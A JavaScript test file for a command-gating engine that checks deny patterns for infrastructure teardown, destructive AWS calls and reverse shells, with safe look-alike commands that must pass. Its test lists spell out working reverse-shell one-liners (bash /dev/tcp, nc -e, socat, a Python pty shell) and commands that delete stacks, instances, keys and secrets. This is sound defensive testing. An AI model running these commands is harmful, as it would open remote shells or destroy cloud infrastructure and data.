'use strict';
// Three deny-pack gates (category ideas from Kiro Crew's public security docs). They warn by default
// (only default hard-block ids block); this test checks the patterns, and the default posture
// through the engine's own exports.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

delete process.env.THUMBGATE_HARD_BLOCK_GATES;
const engine = require('../scripts/gates-engine');

const gates = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'config', 'gates', 'default.json'), 'utf8')).gates;
const byId = (id) => gates.find((g) => g.id === id);
const hit = (id, cmd) => new RegExp(byId(id).pattern).test(cmd);

const CASES = {
  'iac-teardown': {
    must: ['cdk destroy', 'npx cdk destroy --all', 'cdk --profile x destroy', 'cdk -a app destroy', 'pulumi -s dev destroy', 'pulumi --stack dev destroy -y', 'yarn cdk destroy', 'pulumi destroy -y', 'sam delete --stack-name x', 'sls remove', 'aws cloudformation delete-stack --stack-name s', 'sudo cdk destroy'],
    pass: ['cdk synth', 'cdk diff', 'pulumi preview', 'sam deploy', 'aws cloudformation describe-stacks', 'git commit -m "document cdk destroy"', 'echo "pulumi destroy later" > todo.txt'],
  },
  'aws-destructive': {
    must: ['aws ec2 terminate-instances --instance-ids i-1', 'aws --profile p ec2 terminate-instances --instance-ids i-1', 'aws --region us-east-1 rds delete-db-instance --db-instance-identifier x', 'aws dynamodb delete-table --table-name t', 'aws iam delete-role --role-name r', 'aws kms schedule-key-deletion --key-id k', 'aws secretsmanager delete-secret --secret-id s', 'AWS_PROFILE=p aws eks delete-cluster --name c', 'aws ec2 delete-volume --volume-id v', 'aws s3api delete-objects --bucket b --delete d'],
    pass: ['aws ec2 describe-instances', 'aws --profile p ec2 describe-instances', 'aws rds describe-db-instances', 'aws iam list-roles', 'aws s3 ls', 'echo "aws ec2 terminate-instances" >> notes.txt', 'git commit -m "docs: aws iam delete-role"'],
  },
  'reverse-shell': {
    must: ['bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', 'exec 5<>/dev/tcp/10.0.0.1/4444', 'nc -e /bin/sh 10.0.0.1 4444', 'ncat 10.0.0.1 4444 --exec /bin/bash', 'socat TCP:10.0.0.1:4444 exec:/bin/bash', 'python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);pty.spawn("sh")\''],
    pass: ['nc -z localhost 5432', 'nc -l 8080', 'curl http://localhost:3000', 'bash -c "echo hi"', 'python3 -c "import socket; print(socket.gethostname())"',
      "timeout 1 bash -c '</dev/tcp/localhost/5432'", 'git commit -m "docs: nc -e is how reverse shells start"', 'echo "socat x exec:y"', 'grep -rn "bash -i >&" docs/'],
  },
};

for (const [id, { must, pass }] of Object.entries(CASES)) {
  test(`${id}: matches the destructive class, passes the nearest safe neighbours`, () => {
    assert.ok(byId(id), `${id} exists`);
    for (const c of must) assert.ok(hit(id, c), `${id} should match: ${c}`);
    for (const c of pass) assert.ok(!hit(id, c), `${id} should pass: ${c}`);
  });
}

test('deny packs warn by default, are not floors, and say their limit', () => {
  for (const id of Object.keys(CASES)) {
    assert.match(byId(id).message, /command text only/);
    assert.equal(engine.DEFAULT_HARD_BLOCK_GATE_IDS.has(id), false, `${id} must not be a default hard block`);
    assert.equal(engine.isDefaultHardBlock({ gate: id }), false, `${id} default posture is warn`);
    assert.equal(engine.isNeverUnblockable(id), false, `${id} is not a floor`);
  }
});
